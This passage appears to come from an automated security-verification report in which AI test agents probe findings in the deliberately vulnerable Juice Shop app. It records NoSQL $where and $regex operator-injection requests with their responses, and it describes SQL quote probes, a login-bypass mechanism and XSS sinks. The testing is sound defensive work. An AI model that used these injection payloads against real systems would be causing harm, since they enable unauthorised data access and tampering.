{"status":"success","data":[{"orderId":"nonexistentorderzzz187648187648xx"}]}
```

**Attack · step 13** (false condition) · `GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28187648%3D%3D%3D189171%29%20%26…` as anonymous → 200, 77 bytes

```text
Compared with the normal request in step 6: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "nonexistentorderzzz" → "nonexistentorderzzz187648189171xx".
```

```http
GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28187648%3D%3D%3D189171%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"nonexistentorderzzz187648189171xx"}]}
```

**Attack · step 14** (true condition, second form) · `GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28189171%21%3D%3D187648%29%20%26…` as anonymous → 200, 77 bytes

```text
Compared with the false condition, second form in step 15: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "nonexistentorderzzz189171189171xx" → "nonexistentorderzzz189171187648xx".
```

```http
GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28189171%21%3D%3D187648%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"nonexistentorderzzz189171187648xx"}]}
```

**Attack · step 15** (false condition, second form) · `GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28189171%21%3D%3D189171%29%20%26…` as anonymous → 200, 77 bytes

```text
Compared with the normal request in step 6: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "nonexistentorderzzz" → "nonexistentorderzzz189171189171xx".
```

```http
GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28189171%21%3D%3D189171%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"nonexistentorderzzz189171189171xx"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/track-order/:id` as code.
- **Test** — Recorded 11 HTTP responses, including responses to true and false conditions.
- **Result** — the selected JSON field is absent or null in every recorded answer; inspect read_response and select the result field with revise_observation.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the selected JSON field is absent or null in every recorded answer; inspect read_response and select the result field with revise_observation.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id
Template   ["nonexistentorderzzz' && {{predicate}} && 'x'=='x"]
Responses  baseline 200, 63 B; crafted 200, 77 B

the agent said: "If the id path segment is embedded unsanitized in the $where predicate, a quote-breaking payload that makes the predicate always-true returns orders while an always-false one returns none, differing from a non-matching baseline."

experiment check: the selected JSON field is absent or null in every recorded answer; inspect read_response and select the result field with revise_observation
verdict not accepted: step 17 is not an answered request; cite only the experiments' requests (steps 6-15)  (plain: a re-read of earlier answers is not a new request; the proof may cite only the requests the test actually sent)
verdict not accepted: the selected JSON field is absent in a baseline answer; correct it with revise_observation (experiment of step 5)
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-042-b7fb03203a263c7b-poc.har`, `evidence/T-042-b7fb03203a263c7b-nosql-where-injection-in-order-tracking-http-1.png`

<a id="t-118"></a>
#### 🟨 T-118 · NoSQL operator injection in review like — routes/likeProductReviews.ts:25

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-943 · injection | clear | 2026-12-19 19:55 UTC | [F-118](../assessment/appsec-assessment-juice-shop-standard.html#t-118) |

**Why not confirmed:** No proof: the test ran, but the controls stopped at step 14, where control 'baseline #1' got no answer.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| **6** | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| **7** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| **8** | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| **9** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-118-12c6b84523473691-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Step 6** · `POST /rest/products/reviews` as account-1 → 400, 24 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦(vrffa547dca520c8802⟧"}}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"Wrong Params"}
```

**Step 7** · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦vrffa547dca520c8802⟧"}}

HTTP/1.1 404 Not Found
content-type: application/json; charset=utf-8

{"error":"Not found"}
```

**Step 8** · `POST /rest/products/reviews` as account-1 → 400, 24 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦(vrffa547dca520c8802⟧"}}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"Wrong Params"}
```

**Step 9** · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦vrffa547dca520c8802⟧"}}

HTTP/1.1 404 Not Found
content-type: application/json; charset=utf-8

{"error":"Not found"}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 5 HTTP responses, including responses to syntax-breaking and balanced inputs. Request entries without a recorded response: 2.
- **Result** — the controls stopped at step 14, where control 'baseline #1' got no answer.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the controls stopped at step 14, where control 'baseline #1' got no answer.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/products/reviews
Responses  crafted 400 · 404

the agent said: "id accepts a Mongo $in operator object, letting account-1 like a review never liked by matching via operator instead of exact id; update result nModified field distinguishes a match from no match."

experiment check: the controls stopped at step 14, where control 'baseline #1' got no answer
```

</details>

Cross-run key `routes/likeproductreviews.ts|CWE-943` · files: `evidence/T-118-12c6b84523473691-poc.har`, `evidence/T-118-12c6b84523473691-nosql-operator-injection-in-review-like-http-1.png` · [test details](#details-t-118)

### Cross-Site Scripting (XSS)

<a id="t-028"></a>
#### 🟨 T-028 · Stored XSS in about page feedback gallery — about.component.ts:120

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-79 · XSS | clear | 2026-12-19 20:03 UTC | [F-028](../assessment/appsec-assessment-juice-shop-standard.html#t-028) |

**Why not confirmed:** Agent's assessment: Source analysis confirms feedback.comment is concatenated into HTML and rendered via bypassSecurityTrustHtml+innerHTML in about.component.ts (lines 118-120), consistent with the stored XSS mechanism described.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 6 | `GET /rest/captcha/` | anonymous | 200, 47 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 2.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: Source analysis confirms feedback.comment is concatenated into HTML and rendered via bypassSecurityTrustHtml+innerHTML in about.component.ts (lines 118-120), consistent with the stored XSS mechanism described.

Cross-run key `frontend/src/app/about/about.component.ts|CWE-79` · files: `evidence/T-028-poc.har`, `evidence/T-028-stored-xss-in-about-page-feedback-gallery-http-1.png` · [test details](#details-t-028)

<a id="t-029"></a>
#### 🟨 T-029 · Stored XSS in administration feedback table — administration.component.ts:92

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-79 · XSS | needs-attention | 2026-12-19 20:04 UTC | [F-029](../assessment/appsec-assessment-juice-shop-standard.html#t-029) |

**Why not confirmed:** Agent's assessment: Source confirms the sink: administration.component.ts bypasses Angular sanitization via bypassSecurityTrustHtml on feedback.comment and binds it with innerHTML in the admin table/detail dialog, so stored feedback comments are not sanitized….

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 7 | `GET /api/Captchas/` | anonymous | 500, 2428 bytes |
| 8 | `GET /api/Captchas` | anonymous | 500, 2426 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: Source confirms the sink: administration.component.ts bypasses Angular sanitization via bypassSecurityTrustHtml on feedback.comment and binds it with innerHTML in the admin table/detail dialog, so stored feedback commen….

Cross-run key `frontend/src/app/administration/administration.component.ts|CWE-79` · files: `evidence/T-029-poc.har`, `evidence/T-029-stored-xss-in-administration-feedback-table-http-1.png` · [test details](#details-t-029)

<a id="t-030"></a>
#### 🟨 T-030 · DOM XSS — search-result.component.ts:146

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-79 · XSS | clear | 2026-12-19 20:05 UTC | [F-030](../assessment/appsec-assessment-juice-shop-standard.html#t-030) |

**Why not confirmed:** Agent's assessment: Source confirms the sink: filterTable() at search-result.component.ts:146 passes the unsanitized q query parameter through bypassSecurityTrustHtml and binds it via innerHTML, with the route registered at path 'search' in app.routing.ts.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: Source confirms the sink: filterTable() at search-result.component.ts:146 passes the unsanitized q query parameter through bypassSecurityTrustHtml and binds it via innerHTML, with the route registered at path 'search' i….

Cross-run key `frontend/src/app/search-result/search-result.component.ts|CWE-79` · [test details](#details-t-030)

<a id="t-003"></a>
#### 🟨 T-003 · Angular Sanitizer Bypass XSS

**Undecided** · confidence low · 🟡 Medium, unchanged

**Limits:** 2 of 2 variants tested. The evidence does not establish a conclusive result for this finding.

[test details](#details-t-003)

##### 🟨 Variant variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-79 · XSS | clear | 2026-12-19 20:00 UTC | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

**Why not confirmed:** Agent's assessment: Source review found searchValue is typed as SafeHtml and bound via [innerHTML] in search-result.component.html, but no live assignment in search-result.component.ts was located that passes the query parameter through a DomSanitizer bypass ….

- **Deviation:** Ran out of allowed decision steps before locating the live assignment of searchValue from the query parameter, so no http_request/browser_check against /#/search with a candidate payload could be justified or executed.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: Source review found searchValue is typed as SafeHtml and bound via [innerHTML] in search-result.component.html, but no live assignment in search-result.component.ts was located that passes the query parameter through a ….

Cross-run key `frontend/src/app/about/about.component.ts|CWE-79`

##### 🟨 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-79 · XSS | clear | 2026-12-19 20:01 UTC | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

**Why not confirmed:** No proof: the agent's negative verdict failed the proof check: declare a hypothesis and cite a reference plus a fresh test attempt.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 5 | `GET /rest/captcha/` | account-1 | 200, 48 bytes |
| 6 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 1.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's negative verdict failed the proof check: declare a hypothesis and cite a reference plus a fresh test attempt.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: declare a hypothesis and cite a reference plus a fresh test attempt
```

</details>

Cross-run key `frontend/src/app/about/about.component.ts|CWE-79` · files: `evidence/T-003-15a649fede2e3d77-poc.har`, `evidence/T-003-15a649fede2e3d77-angular-sanitizer-bypass-xss-http-1.png`

<a id="t-103"></a>
#### 🟨 T-103 · Stored XSS — administration.component.ts:74

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-79 · XSS | clear | 2026-12-19 20:08 UTC | [F-103](../assessment/appsec-assessment-juice-shop-standard.html#t-103) |

**Why not confirmed:** Agent's assessment: The sink (innerHTML via bypassSecurityTrustHtml on user.email) was confirmed present in source (step 1).

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The sink (innerHTML via bypassSecurityTrustHtml on user.email) was confirmed present in source (step 1).

Cross-run key `frontend/src/app/administration/administration.component.ts|CWE-79` · [test details](#details-t-103)

<a id="t-104"></a>
#### 🟨 T-104 · DOM XSS — data-export.component.ts:72

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🟡 Medium, unchanged | CWE-79 · XSS | not-reviewed | 2026-12-19 20:09 UTC | [F-104](../assessment/appsec-assessment-juice-shop-standard.html#t-104) |

**Why not confirmed:** Limit reached: the run's time limit; raise it with --max-duration.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 6 | `GET /rest/products` | account-1 | 500, 2428 bytes |
| 7 | `GET /rest/products/1` | account-1 | 500, 2432 bytes |
| 8 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 3 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Limit reached: the run's time limit; raise it with --max-duration.

Cross-run key `frontend/src/app/data-export/data-export.component.ts|CWE-79` · files: `evidence/T-104-poc.har` · [test details](#details-t-104)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-005"></a>
<details>
<summary>T-005: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/products/search
  hypothesis: q is concatenated unsanitized into LIKE clause, so a single quote breaks out and alters query logic
```

**Test agent's explanation** (not proof)

```text
Unauthenticated GET /rest/products/search?q= with a single quote reliably triggers a backend SQL engine error (500), while the balanced double-quote counterpart ('') and other metacharacter controls return 200 OK, consistently across two repetitions. This confirms q is concatenated unsanitized into a raw SQL string, allowing syntax alteration as described in the finding.
```

**Other observations** (not verified)

```text
Other metacharacters (", `) did not break the query, consistent with a single-quoted string literal context as hypothesized.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-005-879ca3f950973632-sql-injection-in-product-search-query-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-035"></a>
<details>
<summary>T-035 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/products/search
  hypothesis: q is concatenated unsanitized into a LIKE clause; probe for SQL control-character errors.
```

**Test agent's explanation** (not proof)

```text
The control-character probe shows the single-quote metacharacter in q reliably breaks the backend SQL query (engine_error=true, status 500) while its balanced/escaped counterpart does not (status 200), across two repeated trials. This behavioural difference confirms unsanitized concatenation of q into a raw SQL string at routes/search.ts:23, matching the finding's described sink. Double-quote and backtick controls did not break the query, consistent with the quoting style used in the LIKE clause (single-quoted string literal).
```

**Other observations** (not verified)

```text
Only the single-quote control character caused an engine error; double-quote and backtick controls behaved identically to their balanced counterparts, confirming the injection point is the single-quoted SQL string literal.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-035 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-035: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: time.
```

</details>

<a id="details-t-011"></a>
<details>
<summary>T-011: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/user/login
  hypothesis: Testing control-character handling on email field to check for SQL syntax break before injection attempt
    (vrff122df54).
```

**Test agent's explanation** (not proof)

```text
The error-probe control set confirms SQL injection in the login email field at routes/login.ts:34. An unbalanced single quote consistently triggers a backend SQL engine error (500, engine_error=true) while its balanced counterpart (two quotes) returns the normal 401 unauthorized, reproduced twice. Double-quote and backtick controls show no such break, isolating the single quote as the SQL metacharacter that breaks query structure, matching the raw string interpolation at the sink (req.body.email concatenated unescaped into the SQL WHERE clause). This demonstrates the attacker can alter query syntax via the email field, consistent with the described authentication-bypass mechanism (closing the quote and commenting out the password check).
```

**Other observations** (not verified)

```text
Only the single-quote character reliably produces a backend SQL engine error paired with a balanced-no-error counterpart, matching the single-quoted string literal construction visible in routes/login.ts:34.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-011-e1a7ebb6d9038ed5-sql-injection-in-login-query-enables-authentication-bypass-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-012"></a>
<details>
<summary>T-012: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/user/login
  hypothesis: A SQL quote in email breaks the backend query, confirming injection before auth-bypass template.
```

**Test agent's explanation** (not proof)

```text
The error-probe control requests for the SQL injection test on /rest/user/login could not be sent because write-mode policy requires every write to carry the finding's marker (vrf80743d01) in path or a value, but the injection payload occupies the email field and the only other field (password) is fixed/redacted by the plan; no control attempt could be completed (steps 4 and 6 both refused for missing marker). No successful request against the target was obtained, so there is no behavioural evidence to confirm or refute the SQL injection hypothesis. Budget for identical write attempts is exhausted (2/2 used).
```

**Other observations** (not verified)

```text
Both attempts to send the error-probe control for email injection were refused by the write-marker policy (steps 4 and 6), preventing any runtime observation of the login endpoint's behavior under injected input.
No alternate field was available to carry the marker without altering the injection payload itself.
Experiment without proof: the controls stopped at step 4, where control 'break ' #1' got no answer
Experiment without proof: the controls stopped at step 6, where control 'break ' #1' got no answer
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 4 (observed). Write request carrying the SQL-quote payload in email was refused by platform policy requiring a verification marker in path/value, which the injection payload and fixed password field could not accommodate.
QA interpretation from review 1. Step 6 (observed). Retry of the same write request was again refused for the same marker-policy reason, exhausting the attempt budget for this control.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-119"></a>
<details>
<summary>T-119: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /rest/products/reviews
  hypothesis: req.body.id accepts a NoSQL operator object
```

**Test agent's explanation** (not proof)

```text
The error_probe confirmed the NoSQL predicate in req.body.id behaves as an injectable operator object in the PATCH /rest/products/reviews sink: a $regex with unbalanced parens caused a backend engine error (steps 6,8), while the balanced counterpart was accepted (steps 7,9), proving that req.body.id is passed unsanitized into the MongoDB query predicate as described at updateProductReviews.ts:18, allowing an authenticated user to supply operator objects (e.g. $in/$ne) as id to match and update multiple reviews, including other users', via the multi:true update.
```

**Other observations** (not verified)

```text
Confirmed via control-character engine-error probe showing the id field is interpreted as a raw MongoDB query operator object rather than a literal id.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-119-2592a40a9c8d0a7f-nosql-operator-injection-in-review-update-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-158"></a>
<details>
<summary>T-158: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 11
  path: /rest/products/reviews
  hypothesis: Control-character probe on id input to establish baseline engine error behavior before operator challenge
```

**Test agent's explanation** (not proof)

```text
Source confirms PATCH /rest/products/reviews uses req.body.id unvalidated as _id filter with multi:true and no author ownership check (step 1). Error-probe controls confirm the id field is spliced into a NoSQL operator context without sanitization: breaking $regex payloads caused engine errors (steps 12,14) while balanced equivalents succeeded (steps 13,15), proving the operator object in id is interpreted by the MongoDB query engine rather than treated as a literal string. This confirms account-2 can submit a Mongo operator object as id and have it processed as a query filter, which given the multi:true and missing ownership check in the source enables cross-account review message overwrite.
```

**Other observations** (not verified)

```text
Full exploitation (verifying another account's review message actually changed) was not performed to avoid tampering with another account's record per intrusive-mode rules; the NoSQL injection primitive into the ownership-unchecked update sink is proven via engine-error differential.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-158-277873f9be3a4cb3-review-update-without-ownership-check-http-2.png`, `evidence/T-158-277873f9be3a4cb3-review-update-without-ownership-check-http-3.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-040"></a>
<details>
<summary>T-040 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/:id/reviews
  hypothesis: id path param is concatenated unescaped into $where JS predicate; a true tautology returns all reviews
    (nonempty) while a false condition returns an empty array, distinct from baseline numeric match.
- step: 12
  path: /rest/products/:id/reviews
  hypothesis: id path param is concatenated into a $where JS predicate; ANDing a true predicate with baseline returns
    same reviews, false suppresses them.
```

**Test agent's explanation** (not proof)

```text
Both boolean-control experiments (tautology-based and AND-predicate-based) show true and false payloads producing identical, non-baseline results (empty review lists) across two independent trials each, while the baseline numeric id returns actual reviews. This pattern matches id being cast with Number() (NaN for any non-numeric string), which nullifies the $where predicate for all injected inputs regardless of truth value, rather than a working injection channel. No request achieved differential true/false behavior needed to prove $where injection is exploitable in the current configuration.
```

**Other observations** (not verified)

```text
Injected payloads consistently yielded empty data (length 30) for both true and false predicates, consistent with Number(req.params.id) casting non-numeric strings to NaN and short-circuiting the $where match, i.e. the challenge-flag-off code path is active and the Number cast mitigates injection for this input in the current runtime configuration.
Experiment without proof: the true predicates produced an empty observation; choose a signal present when the condition holds
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 12 (observed). Two independent boolean-control experiments (tautology vs false, and AND-predicate true vs false) on /rest/products/:id/reviews both show true and false injected predicates returning identical empty results, while baseline numeric id returns actual reviews — consistent with Number(NaN) nullifying the $where predicate rather than a working injection channel.
QA interpretation from review 1. Step 23 (open). No experiment achieved a differential true/false response for showProductReviews.ts in this deployment configuration, so exploitability of the truncating (challenge-enabled) branch for this route remains unconfirmed here; the sibling trackOrder.ts path (variant-002) was not tested in this attempt.
```

</details>
<details>
<summary>T-040 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/track-order/:id
  hypothesis: id is embedded unsanitized in a $where JS predicate; true predicates match an order (returning a real
    orderId), false predicates return no match (echoing the injected id back as orderId), proving injection.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: The track-order endpoint echoes the (possibly malicious) id verbatim into result.data[0].orderId whenever no order matches, regardless of whether the injected $where predicate was true or false. This means every control request produced a different orderId value (because the echoed string itself differs), making the chosen text/pointer observation unable to form two stable true/false classes as required: true and false predicate controls both just echoed back their own distinct id strings rather than showing a database-matching difference. No real order exists for any test identity (account-1 has an empty order history), so no baseline match could be established to detect a behavioral difference caused by injected JS logic. Within the remaining budget, no observation could be constructed that splits responses into a true-class and false-class based on the injected predicate's truth value rather than on the superficial difference in echoed input. Evidence available (source confirms id is only regex-stripped or truncated before being concatenated into a $where string) supports attacker control theoretically, but no runtime proof of actual JS evaluation/effect was obtained. Earlier proof attempt was not accepted: step 16 is not an answered request; cite only the experiments' requests (steps 4-13)
```

**Other observations** (not verified)

```text
routes/trackOrder.ts builds a $where predicate by string-concatenating the (filtered/truncated) id without parameterization
No matching order exists for any tested id, so the endpoint always falls into the no-match branch and echoes the id back, preventing a true boolean differential based on query evaluation itself
account-1 has no orders (order-history empty), so no legitimate orderId was available to use as a baseline for a real match/no-match comparison
Prerequisite read: GET /rest/order-history, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: the complementary true predicates did not produce the same observation
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 18 (observed). account-1 has no existing orders, so no baseline true-match could be established to compare against injected predicates.
QA interpretation from review 1. Step 19 (open). The OR-based widening template needed to prove a true predicate matches all order documents was rejected by the tool (AND-only constraint), leaving the true/false distinction unverifiable within budget.
```

</details>
<details>
<summary>T-040: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-041"></a>
<details>
<summary>T-041 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/:id/reviews
  hypothesis: id is concatenated unescaped into a $where predicate; injected boolean sub-predicates change which
    reviews are returned, proving NoSQL injection.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: The $where predicate injection in the id path parameter was tested with boolean true/false sub-predicate controls (1 && (true) vs 1 && (false)) following plan_step 3. All four control pairs (steps 5-8, repeated in 10-13) returned identical empty result sets, while the unmodified baseline '1' returned a non-empty result (steps 4, 9). This means the injected predicate did not reproduce the baseline's true-condition behavior, so no stable true/false split was observed to prove boolean-based injection control over the query. The evidence shows the sink is reachable and the input is concatenated into the $where string (per read_source), but the behavioral-difference proof required by this finding's proof method could not be established with the generated controls within the allowed budget. Earlier proof attempt was not accepted: step 15 is not an answered request; cite only the experiments' requests (steps 4-13)
```

**Other observations** (not verified)

```text
Baseline id=1 returns 395 bytes (non-empty reviews array).
All true and false predicate variants (both control pairs) returned identical empty arrays, giving no boolean split.
Source confirms unsanitized concatenation of req.params.id into a MongoDB $where clause at routes/showProductReviews.ts:36, but this run's behavioral-difference test did not demonstrate exploitable control over query logic.
Experiment without proof: the true predicates produced an empty observation; choose a signal present when the condition holds
```

#### Technical QA

